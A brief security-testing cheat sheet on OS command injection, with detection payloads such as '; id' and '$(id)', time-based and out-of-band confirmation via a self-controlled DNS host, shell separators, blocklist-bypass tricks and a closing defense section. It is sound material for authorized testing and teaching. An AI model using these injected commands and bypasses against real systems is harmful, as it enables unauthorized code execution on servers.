# Command Injection

User input reaches an operating-system shell. Impact is direct code execution on the server, so this is
typically critical.

## Where it lives
Any feature that shells out: ping/traceroute tools, file conversion, archive handling, PDF/image
processing, backup or admin utilities, and anything that passes a parameter into a system call.

## Detect
Inject shell metacharacters after a value and watch for command output or a delay:
```
; id
| id
&& id
`id`
$(id)
%0a id        # newline, where the value lands in a header or is URL-decoded
```
Try each separator — which one works depends on how the command string is built and the OS.

## Blind confirmation
When output is not returned:
- **Time-based** — `; sleep 5` (Unix) / `& ping -n 5 127.0.0.1` (Windows); measure the delay.
- **Out-of-band** — make the server resolve or request a host you control
  (`; nslookup unique.yourdomain`), and watch your listener.

## Operators & cross-platform
- Unix separators: `;`  `&&`  `||`  `|`  newline  `$(...)`  `` `...` ``
- Windows separators: `&`  `&&`  `|`  `||`
- `id` / `whoami` / `hostname` make quick, safe proofs of execution.

## Filter bypass (concepts)
- Break up keywords with quotes or shell variables so a blocklist misses them.
- Use alternative whitespace (`${IFS}`) when spaces are filtered.
- Encode the command and decode it on the server where a decoder is in the path.
Keep proofs benign; demonstrate execution, don't damage the host.

## Defense
Avoid invoking a shell — call programs with an argument array and no shell interpolation. If a shell is
unavoidable, strict allow-list the input, never pass raw user data as arguments, and run with least
privilege.